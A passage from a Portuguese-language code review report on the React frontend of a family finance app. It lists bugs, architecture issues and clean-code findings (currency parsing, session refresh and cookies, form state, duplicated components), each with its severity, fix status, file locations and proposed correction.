- **Problema:** o `reset` carrega `quantidadeParcelasDesejada`, mas o efeito roda em seguida sem forma selecionada e executa `setValue('quantidadeParcelas', 1)`.
- **Impacto:** compra planejada em 10x vai inteira para uma fatura se o usuário não redigitar. O teste (`RealizarCompraPlanejadaPage.test.tsx:185`) digita o valor manualmente e não pega.
- **Correção:** forçar 1 só com forma não-cartão efetivamente selecionada; ao selecionar cartão, restaurar o valor desejado.

#### BUG-30 — Nova compra planejada: opções inconsistentes e erro de validação invisível
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 (contas sintéticas já eram filtradas por `mapContaGerencialHierarchyData`) · **Origem:** features-c
- **Onde:** `features/compras-planejadas/NovaCompraPlanejadaPage.tsx:88-94, 108, 125-130, 409-432`; `features/compras-planejadas/ComprasPlanejadasListPage.tsx:109`; `features/compras-planejadas/schemas.ts:35-41`.
- **Problema:** (1) carga inicial de pagadores com `pageSize: 100` sem `ehPagador`, recarga pós-quick-add com 500 e `ehPagador: true`; (2) contas gerenciais sem filtro `aceitaLancamentos`; (3) ao desligar "Parcelável" o campo some mas o valor permanece.
- **Impacto:** lista muda após um quick-add; conta sintética selecionável; erro "deve ser ≥ 2" sem lugar para aparecer e botão que não faz nada, ou valor enviado com `parcelavel: false`.
- **Correção:** função única de carga de opções; `setValue('quantidadeParcelasDesejada', null)` ao desmarcar.

#### BUG-31 — Configuração LLM: após "Remover configuração" o formulário continua com os valores removidos
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 · **Origem:** features-c
- **Onde:** `features/seguranca/ConfiguracaoLlmPage.tsx:66-71, 137-140`.
- **Problema:** `setInicializado(false)` roda antes do `await invalidateQueries`; o efeito reaplica o dado antigo do cache.
- **Impacto:** card mostra "padrão do servidor", mas o formulário segue com provedor/modelos antigos; um "Salvar" recria a configuração removida. O teste (`ConfiguracaoLlmPage.test.tsx:195-207`) só verifica a chamada.
- **Correção:** após o `await`, aplicar o resultado (`qc.fetchQuery` → `aplicarConfiguracao`).

#### BUG-32 — Fechamento do mês: falhas de consulta e de fechar/reabrir são silenciosas
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 · **Origem:** features-c
- **Onde:** `features/fechamento/FechamentoPage.tsx:26-28`.
- **Problema:** `useQuery` só usa `data`/`isLoading`; as mutations `fechar`/`reabrir` não têm `onError`; "Fechar mês" não pede confirmação.
- **Impacto:** recusa 409/422 → botão volta ao normal sem mensagem; GET com 4xx deixa só o cabeçalho.
- **Correção:** `PageState` de erro, `onError` com `notify` + refetch do checklist, confirmação inline.

#### BUG-33 — Simulador de compra interpreta "1.500,00" como R$ 1,50
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (valor com `CurrencyInput`) · **Origem:** features-c
- **Onde:** `features/simulador/SimuladorCompraPage.tsx:100`.
- **Problema:** `valor.replace(/[^\d,.-]/g,'').replace(',', '.')` → "1.500.00" → `parseFloat` = 1.5.
- **Impacto:** simulação inteira calculada sobre R$ 1,50.
- **Correção:** usar `shared/CurrencyInput` (atenção a BUG-38).

#### BUG-34 — Simulador trata a compra à vista como despesa mensal e pode recomendar parcelar com juros
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (à vista não soma à despesa mensal; recomenda à vista quando o saldo cobre e preserva um mês de despesas, parcelado só com reserva comprometida ou saldo insuficiente; "meses para recuperar" não se aplica ao parcelado; resultado só com dados carregados e erro com nova tentativa) · **Origem:** features-c
- **Onde:** `features/simulador/usePurchaseSimulator.ts:56, 67, 96-100`; `features/simulador/SimuladorCompraPage.tsx:96-98`.
- **Problema:** `comprometimentoAposCompra` à vista soma o valor cheio à despesa do mês; enquanto as queries carregam, saldo/receita são 0 (alertas falsos, sem loading/erro); `mesesParaRecuperar` do parcelado não tem significado.
- **Impacto:** compra de R$ 5.000 com saldo de R$ 50.000 → "Recomendado: 12x" pagando ~R$ 1.000 de juros.
- **Correção:** à vista decidir por saldo remanescente; recomendar parcelado só com juros = 0 ou reserva comprometida; bloquear o resultado até os dados carregarem.

#### BUG-35 — Alertas: ativar/desativar push altera `pushAtivo` só no estado local
**Severidade:** MÉDIO · **Status:** Corrigido no PR #513 · **Origem:** features-c
- **Onde:** `features/alertas/AlertasConfigPage.tsx:239-242, 250-258`.
- **Problema:** `handleSubscribePush` registra a subscription e mostra "Push ativado", mas `pushAtivo: true` só persiste se o usuário clicar em "Salvar configurações". E-mail destinatário não é validado quando `emailAtivo`; texto "use Chrome ou Firefox" não cobre iOS (push só com PWA instalado).
- **Impacto:** usuário ativa, vê sucesso, sai → nenhuma notificação chega.
- **Correção:** salvar a configuração na própria ação; validar e-mail; ajustar o texto para iOS.

#### BUG-36 — Refresh concorrente (duas abas / dois caminhos) derruba a sessão perdedora
**Severidade:** MÉDIO · **Status:** Corrigido no PR #512 (`services/http/session-refresh.ts`: promise única compartilhada pelo interceptor e pelo `ProtectedRoute`, Web Lock `cf-refresh` entre abas e segunda tentativa antes de encerrar a sessão) · **Origem:** core
- **Onde:** `routes/ProtectedRoute.tsx:45`; `services/http/api-client.ts:36-54`; `backend:AuthAppService.cs:60-88` (rotação revoga o token usado).
- **Problema:** dois caminhos independentes de refresh; dedupe só por aba.
- **Impacto:** navegador restaura duas abas → uma recebe 401 → login com "Sessão expirada"; em dev o StrictMode reproduz.
- **Correção:** ponto único de refresh (promise compartilhada), `navigator.locks.request('cf-refresh', ...)` entre abas e segunda tentativa antes de limpar.

#### BUG-37 — `FilterCard` monta os filhos duas vezes quando o sheet está aberto
**Severidade:** MÉDIO · **Status:** Corrigido no PR #517 (`hooks/useMediaQuery`; `FilterCard` renderiza os filhos uma única vez — card no desktop, botão + sheet no compacto —, fecha o sheet ao virar desktop e com Esc, mostra a contagem de filtros ativos via `usePersistedFilters().activeCount`) · **Origem:** ui-base
- **Onde:** `components/layout/FilterCard.tsx:63-65` (portal) e `:96-97` (card desktop `hidden lg:block`, sempre montado).
- **Problema:** componentes com estado interno existem em duplicata, `id`s se repetem, listeners em `document` dobram.
- **Impacto:** render dobrado em toda listagem no celular; `getByLabelText` ambíguo; divergência ao girar o aparelho com o sheet aberto.
- **Correção:** decidir o modo com `matchMedia('(min-width:1024px)')` (hook de `AppDataTable.tsx:128-155` extraído para `hooks/useMediaQuery`) e renderizar `children` uma vez; aproveitar para mostrar contagem de filtros ativos.

#### BUG-38 — `CurrencyInput`: "1.500" vira R$ 1,50
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (sem vírgula, `^\d{1,3}(\.\d{3})+$` é milhar; testes para `1.500`, `1.234.567`, `12.5`) · **Origem:** ui-base
- **Onde:** `shared/currency.ts:58-79` (`parseEditableCurrencyInput`), usado por `shared/CurrencyInput.tsx:41,48` em 10 telas; teste `currency.test.ts:82-84`.
- **Problema:** sem vírgula, o ponto é tratado como decimal; com dois pontos (`'1.234.567'`) retorna `null` e o campo é limpo sem aviso.
- **Impacto:** usuário digita "1.500" e grava 1,50 se não reparar.
- **Correção:** sem vírgula, tratar `^\d{1,3}(\.\d{3})+$` como milhar; manter `1234.56` como decimal; testes para `1.500`, `1.234.567`, `12.5`.

#### BUG-39 — `DateInput` mantém texto parcial na tela enquanto o valor do formulário continua o antigo
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (`onBlur` descarta o texto parcial; `aria-label` dos dias fora do mês com a data real e contraste legível) · **Origem:** ui-base
- **Onde:** `components/forms/DateInput.tsx:401-412, 431, 440-456` (sem `onBlur`); `:274`, `:281`.
- **Problema:** `typed` só é limpo com data completa, Enter válido ou Esc. Além disso o `aria-label` dos dias fora do mês usa `viewMonth` e o contraste dessas células clicáveis é 1,13:1.
- **Impacto:** tela mostra "10/12/20" e o formulário envia 2026-12-10.
- **Correção:** `onBlur` → `setTyped(null)` (opcionalmente sinalizar erro); corrigir `aria-label` e estilo dos dias fora do mês.

#### BUG-40 — Lançamento rápido: divisão entre pagadores pode ser enviada sem fechar com o valor
**Severidade:** MÉDIO · **Status:** Corrigido no PR #514 (`podeSalvar` exige que a divisão feche; mudar o valor limpa `membrosValores`; divisão em centavos) · **Origem:** ui-base
- **Onde:** `components/quick-launch/QuickLaunchButton.tsx:445-454, 577-579, 592, 894-908, 1008-1010`.
- **Problema:** `membrosValores` não é recalculado quando `valor` muda nem validado no submit.
- **Impacto:** valor 100 dividido `[70,30]`, depois valor 200 → UI mostra "faltam R$ 100,00" mas "Lançar" envia a soma errada (resultado depende da validação do backend).
- **Correção:** incluir `totalFecha` em `podeSalvar` e limpar `membrosValores` quando `valor` mudar.

#### BUG-41 — Carga de opções e de detalhe dos formulários sem tratamento de erro nem cancelamento
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (opções carregadas com `allSettled` e aviso visível em contas e cadastros; detalhe descartado ao trocar de `:id`; erro de campo que o formulário não exibe vai para o resumo via `applyApiErrorToForm`; `ReembolsoModal` mostra falha das contas gerenciais) · **Origem:** financeiro, features-b
- **Onde:** `FAF/useFinancialAccountForm.ts:192-210, 222-252`; `fin/ReembolsoModal.tsx:67`; `features/cadastros/MasterDataFormPage.tsx:316-328, 344-365, 416-421`.
- **Problema:** `Promise.all` de loaders sem `catch` (um falha → todos os combos vazios, sem mensagem); `loadDetail` sem guarda ao trocar de `:id`; erro de validação do servidor em campo inexistente no form não aparece.
- **Impacto:** formulário silenciosamente quebrado em falha parcial.
- **Correção:** migrar opções e detalhe para `useQuery` (a lista já usa as mesmas funções, com cache compartilhado); fallback em `submitError`.

#### BUG-42 — Contas a receber com forma de pagamento "cartão"
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (contas a receber não oferecem formas de cartão e o formulário de receber nunca entra no fluxo de cartão/fatura) · **Origem:** financeiro
- **Onde:** `fin/module-config.tsx:462-486, 707-709`; `FAF/useFinancialAccountForm.ts:179-190, 417-432`.
- **Problema:** o form mostra "Data da compra" e força `dataVencimento = dataCompra` também em receber, mas o payload não leva `dataCompra`; "Incluir na próxima fatura" reenvia sem `forcarProximaFatura`.
- **Impacto:** comportamento incoerente em caso raro.
- **Correção:** filtrar formas de cartão em receber ou tratar explicitamente.

#### BUG-43 — Listagens auxiliares truncadas em silêncio
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`shared/load-all-pages.ts`: opções de cadastros, dashboard, importação do WhatsApp, realizar compra, planos, nova conciliação, lançamento rápido e a checagem de duplicidade buscam todas as páginas) · **Origem:** features-b (BAIXO), features-c (parte de achado MÉDIO), ui-base
- **Onde:** `features/cadastros/module-config.tsx:165-170, 178-184, 220-226` (500), `:189-195` (200), `:343-349` (duplicidade busca 10 itens); `features/dashboard/components/DashboardInvestimentos.tsx:19` (200), `DashboardPlanos.tsx:29` (50), `DashboardFaturasCartao.tsx:16-22` (50); `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx:389-409`, `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:286-289`, `features/planos/PlanosPage.tsx:65-83`, `features/conciliacao/NovaConciliacaoModal.tsx:36` (100/200); `components/quick-launch/QuickLaunchButton.tsx:121, 232` (`ql-pessoas` com 100 enquanto as demais usam 500).
- **Problema:** `pageSize` fixo sem aviso; acima de 200 contas gerenciais a cadeia de ancestrais e o filtro "lançável" ficam errados.
- **Impacto:** improvável em uso familiar; a opção simplesmente não existe no select e totais ficam subestimados.
- **Correção:** reutilizar `loadAllReportPages` para opções/totais; selects de apoio com busca remota.

#### BUG-44 — Totais que misturam naturezas ou incluem itens já liquidados
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (Agenda com total a pagar/receber e "em aberto" separados; alerta de recorrências conta só despesas ativas; Relatórios separam despesas e receitas recorrentes; pendências do dashboard separam a pagar/receber e em atraso por natureza; barra de progresso enganosa removida) · **Origem:** features-b, features-c (parte do achado de Agenda)
- **Onde:** `features/dashboard/components/DashboardPendingActions.tsx:43`; `features/dashboard/pages/DashboardPage.tsx:188-201`; `features/relatorios/relatorios-helpers.ts:90-100`; `features/relatorios/RelatoriosPage.tsx:815-816`; `features/dashboard/components/DashboardKpiGrid.tsx:120`; `features/agenda/AgendaPage.tsx:299-300`.
- **Problema:** "Total pendente" soma a pagar + a receber; faixa de vencidas soma tudo e leva só a `/contas-pagar?status=VENCIDA`; "Comprometimento mensal" soma recorrências a pagar e a receber; contador sem o filtro de responsável; barra do KPI vira 100% com projetado negativo; "Total a pagar/receber" da Agenda soma contas já liquidadas.
- **Impacto:** números sem significado claro.
- **Correção:** separar pagar/receber; revisar ou remover a barra; na Agenda separar "em aberto" de "total do mês" (como `pending-items.ts:20`).

#### BUG-45 — Lote de conciliação de fatura contorna restrições de estorno
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (estorno não gera reembolso: bloqueado na criação e ignorado no preenchimento em lote) · **Origem:** features-c
- **Onde:** `features/conciliacao/ConciliacaoFaturaLote.tsx:20, 24`; `features/conciliacao/ConciliacaoFaturaCampos.tsx:64`; `features/conciliacao/conciliacao-fatura-form.ts:98-106`.
- **Problema:** "Gerar reembolso = Sim" em lote liga `gerarReembolso` também em itens negativos; `montarReembolso` usa `|valor|`.
- **Impacto:** estorno de −R$ 50 gera pedido de reembolso de R$ 50 a receber.
- **Correção:** no lote, ignorar itens com `valor <= 0`; em `montarCriacao`, recusar reembolso com `item.valor <= 0`.

#### BUG-46 — Prévia de parcelas do cartão pula ou duplica competência em compras no fim do mês
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`parcelas-cartao.ts`: competência de cada parcela a partir da fatura da 1ª parcela) · **Origem:** features-c
- **Onde:** `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:129-150`.
- **Problema:** `new Date(year, month-1+parcelaIndex, day)` estoura o mês (31/01 + 1 mês = 03/03).
- **Impacto:** prévia mostra fev, abr, abr (sem março); é só prévia, mas pode divergir do backend.
- **Correção:** somar meses à competência da 1ª parcela; idealmente obter a prévia do backend (como `PreviaReembolsoCell`).

#### BUG-47 — Comparativo de orçamento desalinha meses quando uma consulta falha
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (mês que falhou aparece como "—" e fica fora de média e máximo, com aviso) · **Origem:** features-c
- **Onde:** `features/orcamento/pages/OrcamentoPage.tsx:166-169, 187, 191`.
- **Problema:** `datasets` filtra queries sem dado e depois é indexado pela posição de `competencias`.
- **Impacto:** valores de abril aparecem na coluna de março; média e máximo errados.
- **Correção:** `queries.map(q => q.data)` sem filtrar, tratando `undefined` por coluna ("—").

#### BUG-48 — `ConfirmDialog`: efeito depende de `onClose`/`loading`; cancelar habilitado durante loading
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`onClose`/`loading` em ref, efeito só em `open`, "Cancelar" desabilitado durante o envio) · **Origem:** ui-base
- **Onde:** `components/feedback/ConfirmDialog.tsx:38-89, 121`.
- **Problema:** com `onClose` inline, cada re-render do pai e a troca de `loading` remontam o efeito (foco volta ao gatilho e pula para "Cancelar"); "Cancelar" não é desabilitado em loading.
- **Impacto:** foco instável; cancelamento durante operação em voo.
- **Correção:** refs para `onClose`/`loading`, depender só de `open`; `disabled={loading}` no cancelar.

#### BUG-49 — `downloadBlob` revoga a URL no mesmo tick
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (URL revogada só após 30 s; no iOS instalado usa o compartilhamento de arquivos) · **Origem:** ui-base
- **Onde:** `shared/export/workbook.ts:396-406` (`setTimeout(…, 0)`).
- **Problema:** revogar imediatamente pode cancelar o download em Safari/iOS (não verificado em runtime); em PWA standalone no iOS, `<a download>` com blob é instável.
- **Impacto:** exportação que não baixa em iOS.
- **Correção:** revogar após alguns segundos; no iOS standalone, oferecer `navigator.share({files})`.

#### BUG-50 — Dashboard: mês atual fixado no carregamento do módulo e saldos defasados
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (mês de referência pela data de Brasília, recalculado ao limpar; saldo por conta respeita as contas filtradas; `staleTime` de 30 s) · **Origem:** features-b
- **Onde:** `features/dashboard/pages/DashboardPage.tsx:34` (`CURRENT_MONTH`), `:43-47` + `:214`.
- **Problema:** PWA aberto na virada do mês mantém o mês antigo como padrão; "Saldo por conta" vem da lista de opções com `staleTime` de 5 min e ignora filtro de conta/mês, enquanto o KPI "Saldo Atual" tem 30 s.
- **Impacto:** os dois saldos podem divergir após uma baixa.
- **Correção:** calcular o mês atual no `useState` inicial; mesma política de cache para saldos.

### 3.4 Arquitetura

#### ARQ-01 — Sessão depende de cookie third-party (front e API em sites diferentes)
**Severidade:** ALTO · **Status:** Parcial (PR #516: CSP aceita API relativa e `connect-src 'self'`; o build aceita `VITE_API_BASE_URL=/api/v1` só com rewrite `/api/*` → https em `vercel.json`, e um teste garante que esse rewrite vem antes do catch-all. Falta: adicionar o rewrite com o host real da API, trocar a variável na Vercel e, no backend, cookie first-party `SameSite=Lax`/`Strict` + `Secure`, `ForwardedHeaders` para o IP real atrás do proxy e conferir upload de 128 MB e timeouts longos pelo proxy) · **Origem:** core
- **Onde:** `/vercel.json:2-4` (só o rewrite catch-all, sem proxy de API); `services/http/api-client.ts:42`; `services/http/auth-api.ts:18,24` (`withCredentials` cross-origin); `backend:ControleFinanceiro.Api/Controllers/AuthController.cs:56-63` (`SameSite=None` em produção, `Path=/api/v1/auth`); `security/content-security-policy.ts:3`.
- **Problema:** o refresh token vive em cookie de outro site (`*.vercel.app` ↔ `*.up.railway.app`). Safari/iOS bloqueia cookies third-party por padrão; Chrome anônimo e com proteção de rastreamento também.
- **Impacto:** PWA instalado no iPhone volta à tela de login a cada reabertura e quando o access token expira. Não testado em dispositivo; é o comportamento esperado dado o código e os domínios.
- **Correção:** API same-origin via rewrite antes do catch-all (`/api/:path*` → backend) e `VITE_API_BASE_URL=/api/v1`; cookie passa a first-party (`SameSite=Lax/Strict`), somem os preflights e `connect-src` vira `'self'`. Atenção: `buildContentSecurityPolicy` faz `new URL(apiBaseUrl)` e lança com URL relativa. Testar callback OAuth, upload de 128 MB pelo proxy e timeouts em rotas longas (OCR/agente, até 240 s).

#### ARQ-02 — Regras de negócio multi-entidade orquestradas no cliente, sem atomicidade
**Severidade:** MÉDIO · **Status:** Corrigido no PR #522 (cancelar envia `cancelarContaVinculada: true` e atualizar envia `propagarParaVinculada: true` numa única chamada atômica no backend; o front não lê nem regrava mais a vinculada, e `propagation.ts` foi removido). Antes: PR #516 · **Origem:** financeiro
- **Onde:** `FAF/useFinancialAccountForm.ts:461-482` (cancela a conta e depois a vinculada em duas chamadas), `:547-564` (lê a vinculada e faz PUT completo), `:328-356` (salva e só depois pergunta se propaga).
- **Problema:** falha na 2ª chamada deixa estado parcial com mensagem genérica; o PUT da vinculada passa por `toFormValues`→`buildPayload`, que zera `responsaveisAdicionaisIds` e `origemCompraPlanejadaId` (campos fora do form são reescritos).
- **Impacto:** inconsistência entre conta e vinculada; perda silenciosa de campos.
- **Correção:** `cancelarContaVinculada` e `propagarParaVinculada` como opções dos endpoints de cancelar/atualizar no backend (resolve BUG-02).

#### ARQ-03 — Componentes e hook grandes demais; modais copiados
**Severidade:** MÉDIO · **Status:** Parcial (PR #516: passo 1 — `components/feedback/ChoiceDialog` acessível substitui os 8 diálogos do `SummarySidebar`, o `DuplicateAlertModal` e o `FaturaIndisponivelModal`; passos 2–4 e o `watch()` global ficam para depois, para não conflitar com as correções paralelas nos mesmos arquivos) · **Origem:** financeiro
- **Onde:** `fin/FinancialAccountListPage.tsx` (924 linhas), `FAF/SummarySidebar.tsx` (811; `:23-378` são oito diálogos com o mesmo casco), `fin/module-config.tsx` (759), `FAF/useFinancialAccountForm.ts` (647, 25 `useState`, 70 campos no retorno, tratamento de erro triplicado em `:303-318`, `:368-383`, `:401-415`; `watch()` do form inteiro em `:122`), `fin/MovimentacoesPage.tsx` (672), `fin/FaturaDetailPage.tsx` (567).
- **Problema:** `watch()` global com `mode: 'onChange'` re-renderiza todas as seções e revalida o schema a cada tecla; o objeto `form` inteiro é passado a cada seção.
- **Impacto:** manutenção cara e digitação custosa.
- **Correção (ordem de retorno):** (1) `components/feedback/ConfirmDialog` no lugar dos 8 diálogos + `DuplicateAlertModal` + `FaturaIndisponivelModal`; (2) extrair `useListExport` e `<AccountFilters>`; (3) dividir o hook em `useAccountOptions`, `useAccountDetail`, `useAccountActions`; (4) separar `module-config` em `types.ts`, `options.ts`, `payload.ts`. Há muitos testes acoplados à estrutura.

#### ARQ-04 — CRUD "genérico" com regras de módulo embutidas; quick-adds duplicam schemas
**Severidade:** MÉDIO · **Status:** Parcial (PR #516: `makeToggleStatusAction(api)`, `nullable`/`placeholder` do config respeitados no lugar da lista fixa, `dependsOn` para opções dinâmicas, quick-adds validando com `firstSchemaError` sobre o schema Zod; `sections` e `useFormEffects` por módulo não foram feitos) · **Origem:** features-b
- **Onde:** `features/cadastros/MasterDataFormPage.tsx:121-123, 125-175, 299-304, 367-377, 457-475, 500-523, 542, 680-683`; `features/cadastros/quick-add/*.tsx`; `features/cadastros/module-config.tsx:351-371, 446-466, 573-593, 663-664, 671-672, 697-698, 732-752, 857-877`.
- **Problema:** a página genérica conhece cada módulo por `config.key`/nome de campo; os 5 quick-adds reimplementam validação e payload fora de `schemas.ts`; o bloco toggle-status é copiado 5 vezes.
- **Impacto:** `recebedorPadraoFaturaId`, `formaPagamentoPadraoFaturaId` e `contaGerencialContrariaId` não têm opção "Sem seleção" e não podem ser limpos; campos caem na seção genérica "Dados Complementares"; `nullable`/`placeholder` declarados são ignorados.
- **Correção:** mover para o config `sections`, `optional` por campo, `inputProps` e um hook por módulo (`useFormEffects`); `makeToggleStatusAction(api)`; quick-adds validando com o mesmo schema Zod (`schema.pick`).

### 3.5 Clean code

#### CC-01 — Tipagem frouxa no eixo pagar/receber
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (discriminante `tipo: 'pagar' | 'receber'`; `AnyFinanceiroModuleConfig` com funções em sintaxe de método substitui `<any, any, any>`; casts `Record<string, unknown>` do formulário removidos) · **Origem:** financeiro
- **Onde:** `FinanceiroModuleConfig<any, any, any>` em `fin/FinancialAccountFormPage.tsx:24`, `fin/FinancialAccountListPage.tsx:170`, `FAF/useFinancialAccountForm.ts:69`; casts `(detail as Record<string, unknown>)` em `FAF/useFinancialAccountForm.ts:232-243, 285-293, 509`; `isPagar` por `routeBase.includes('pagar')` (`fin/FinancialAccountListPage.tsx:179`).
- **Problema/impacto:** foi o que permitiu API-01 e a coluna `responsavelNome` de BUG-17.
- **Correção:** tipo `ContaDetalheComum` e discriminante `config.tipo: 'pagar' | 'receber'`.

#### CC-02 — `QuickLaunchButton.tsx` com 1.348 linhas e submit duplicado
**Severidade:** BAIXO · **Status:** Parcial (PR #517: submit único `launchConta` para "Lançar" e "Salvar e lançar outro", `onClose` em ref, `aria-pressed` nas abas de tipo e `QLValorInput` sobre o `CurrencyInput`. A divisão do arquivo em `useQuickLaunchForm`/`QuickLaunchPagadores`/`QuickLaunchTransferForm` fica para a onda de layout do modal, PROD-09) · **Origem:** ui-base
- **Onde:** `components/quick-launch/QuickLaunchButton.tsx:540-629` vs `:647-727` (mesmo `base` + `buildLaunchFn`); `:25-44` (`QLValorInput` reimplementa parse de moeda); `:378-422` (efeito depende de `onClose`, recriado a cada render do pai em `:106`); `:814-825` (abas de tipo sem `aria-pressed`).
- **Problema:** duas cópias do submit que diferem em `contaVinculadaOrigemId` e `onSuccess`; re-render do layout com o modal aberto refaz foco/scroll-lock.
- **Impacto:** correções precisam ser feitas duas vezes (como em API-03).
- **Correção:** extrair `useQuickLaunchForm` (payload único `buildPayload({forcarProximaFatura, vincular})`), `QuickLaunchPagadores`, `QuickLaunchTransferForm`; `onClose` em ref. Há 1.049 linhas de teste, mas com ComboBox/DateInput/CurrencyInput mockados.

#### CC-03 — API inconsistente entre componentes compartilhados; badges e cards duplicados
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 e no PR #520 (`NeonBadge` e `GlassCard` removidos em favor de `StatusBadge`; `NeonLedgerLayout` virou `AppLayout`) · **Origem:** ui-base, financeiro
- **Onde:** `components/forms/ComboBox.tsx:29-33` (`'aria-label'`, `id`, `name`) × `components/forms/DateInput.tsx:7-17` (`ariaLabel`, sem `id`/`name`/`onBlur`/`min`/`max`); `components/data/IconActionButton.tsx:13,24` (`type` descartado); `components/ui/Button.tsx:39,52-57` (como link ignora `disabled`/`loading`/`aria-label`/`title`); `components/data/StatusBadge.tsx:4,8` (`info` idêntico a `success`); `components/forms/FormPrimitives.tsx:7-11`; `components/layout/FilterField.tsx:120-128`; três `StatusBadge` (`fin/FaturasPage.tsx:106`, `fin/RecurrenceDetailPage.tsx:13`, `components/data/StatusBadge`) + `NeonBadge`; `InfoCard` duplicado (`fin/MovimentacaoDetailPage.tsx:11`, `fin/RecurrenceDetailPage.tsx:41`); pasta `components/neon-ledger`/`NeonLedgerLayout` enquanto o tema se declara "Carbon — sem neon/glow" (`styles/theme.css:6,67`; glow em `layouts/NeonLedgerLayout.tsx:216,342,392`).
- **Problema:** convenções diferentes para o mesmo papel.
- **Correção:** padronizar em `aria-label` + `id`; `FilterField`/`FormField` gerando `id` com `useId`; unificar badges em `StatusBadge` (com `info` próprio); renomear para `AppLayout`/`components/ui`.

#### CC-04 — Pequenos pontos em `shared/`
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (datetime ISO formatado pela data; `parseDateGroupHeader` sem "NaN"; `esc` escapa `'`; laço de conta pai com visitados; vencimento vazio → `undefined`; `@page` com margem de 8 mm) · **Origem:** ui-base
- **Onde:** `shared/date.ts:13-19` (`formatDateBR` com datetime ISO pode exibir o dia anterior); `shared/export/printReportShared.ts:89-93` (`parseDateGroupHeader` devolve "NaN …" com datetime), `:7-13` (`esc` não escapa `'`; hoje sem impacto); `shared/conta-gerencial.ts:68-73` (`while` sem proteção contra ciclo em `contaPaiId`); `shared/filters.ts:47-50` (`dataVencimentoInicial/Final` passam `''` enquanto emissão usa `|| undefined`); `shared/export/printReport.ts:105` e `printReportMobile.ts:122` (`@page{margin:0}` corta conteúdo em impressoras sem borda zero).
- **Correção:** `value.slice(0,10)` antes de formatar; `Set` de visitados no laço; normalizar `''` → `undefined`.

#### CC-05 — Duplicações e sobras pequenas no core
**Severidade:** BAIXO · **Status:** Parcial (PR #517: `ListQueryBase` único em `types/api.ts`; `tsconfig` inclui `tests/e2e` e configs; `.claude/launch.json` aponta para `../controle-financeiro-backend`; 404 sem `<a>` dentro de `<button>`. Os helpers `getPaged/getById/post/put` dos serviços HTTP ficam com a onda de API/arquitetura) · **Origem:** core
- **Onde:** `ListQueryBase` definido três vezes (`types/cadastros.ts:11`, `types/compras-planejadas.ts:9`, `types/financeiro.ts:42`); helpers `getPaged/getById/post/put` reimplementados em `services/http/cadastros-api.ts`, `compras-planejadas-api.ts`, `financeiro-api.ts`, `importacoes-whatsapp-api.ts`; `/tsconfig.json:20` não inclui `tests/e2e`, `playwright.config.ts`, `vitest.config.ts` (sem typecheck); `/.claude/launch.json:14` aponta `cwd: ../backend/...`, caminho inexistente; `routes/NotFoundPage.tsx:11-13` (`<Link>` dentro de `<Button>`).
- **Correção:** limpeza oportunista. (Textos sem acento do mesmo achado estão em UX-W-27; BOMs em LMP-10; `error.message` cru em UX-W-30.)

#### CC-06 — Arquivos com JSX comprimido em linhas de 500–2.000 caracteres
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (commit só de formatação com Prettier nos arquivos listados) · **Origem:** features-c
- **Onde:** `features/fechamento/FechamentoPage.tsx:13-17, 31-39`; `features/pendencias/PendingCenterPage.tsx:28-41`; `features/conciliacao/ConciliacaoFaturaGrid.tsx`, `ConciliacaoFaturaCampos.tsx`, `ConciliacaoFaturaLote.tsx`, `RateiosCell.tsx`; `features/investimentos/InvestimentosPage.tsx:654-670`; `features/planos/PlanosPage.tsx:517-538`.
- **Problema/impacto:** componentes inteiros em uma linha; diffs e revisão inviáveis.
- **Correção:** rodar o Prettier nesses arquivos em commit só de formatação.

#### CC-07 — Campo monetário implementado de três jeitos; filtros de escolha única com `MultiSelectFilter`
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`CurrencyInput` com `commitOn="blur"` no lugar do `QLValorInput`; `ReembolsoModal` com `CurrencyInput` e `DateInput`; `formatCurrencyBRL` no lugar de `Intl`/`toLocaleString` avulsos; `SelectFilter` nos filtros de escolha única) · **Origem:** financeiro, features-c, ui-base
- **Onde:** `CurrencyInput` × `<input type="number">` (`fin/ReembolsoModal.tsx:165-174`) × `ValorInput` caseiro (`FAF/ResponsaveisChipsSection.tsx:172-207`) × `QLValorInput` (`components/quick-launch/QuickLaunchButton.tsx:25-44`); data nativa em `fin/ReembolsoModal.tsx:269`; `Intl.NumberFormat`/`toLocaleString` avulsos (`FAF/TermsValueSection.tsx:207-208`, `FAF/ResponsaveisChipsSection.tsx:151-154, 186`) em vez de `formatCurrencyBRL`; `MultiSelectFilter` com `next[0]` em `fin/MovimentacoesPage.tsx:441-447`, `fin/RecurrenceListPage.tsx:175-183`, `features/importacoes-whatsapp/ImportacoesWhatsappPage.tsx:142-167`.
- **Problema:** cada reimplementação tem seu próprio bug de parse (BUG-13d, BUG-33, BUG-38); a UI sugere multi-seleção onde só um valor vale.
- **Correção:** um único `CurrencyInput` e `formatCurrencyBRL`; `SelectFilter` para escolha única.

#### CC-08 — Avisos de depreciação do antd no console (Família/WhatsApp/Convite)
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 (`Alert title`, `Space orientation`, `List` trocado por lista simples; teste garante ausência de aviso de depreciação) · **Origem:** telas, features-c
- **Onde:** `features/familia/AceitarConvitePage.tsx:76` e `features/familia/FamiliaPage.tsx:310` (`<Space direction="vertical" orientation="vertical">`, as duas props juntas); `features/agente/WhatsappVinculoPage.tsx` (`Alert message`, `List` deprecated, `Form.Item` com mais de um filho).
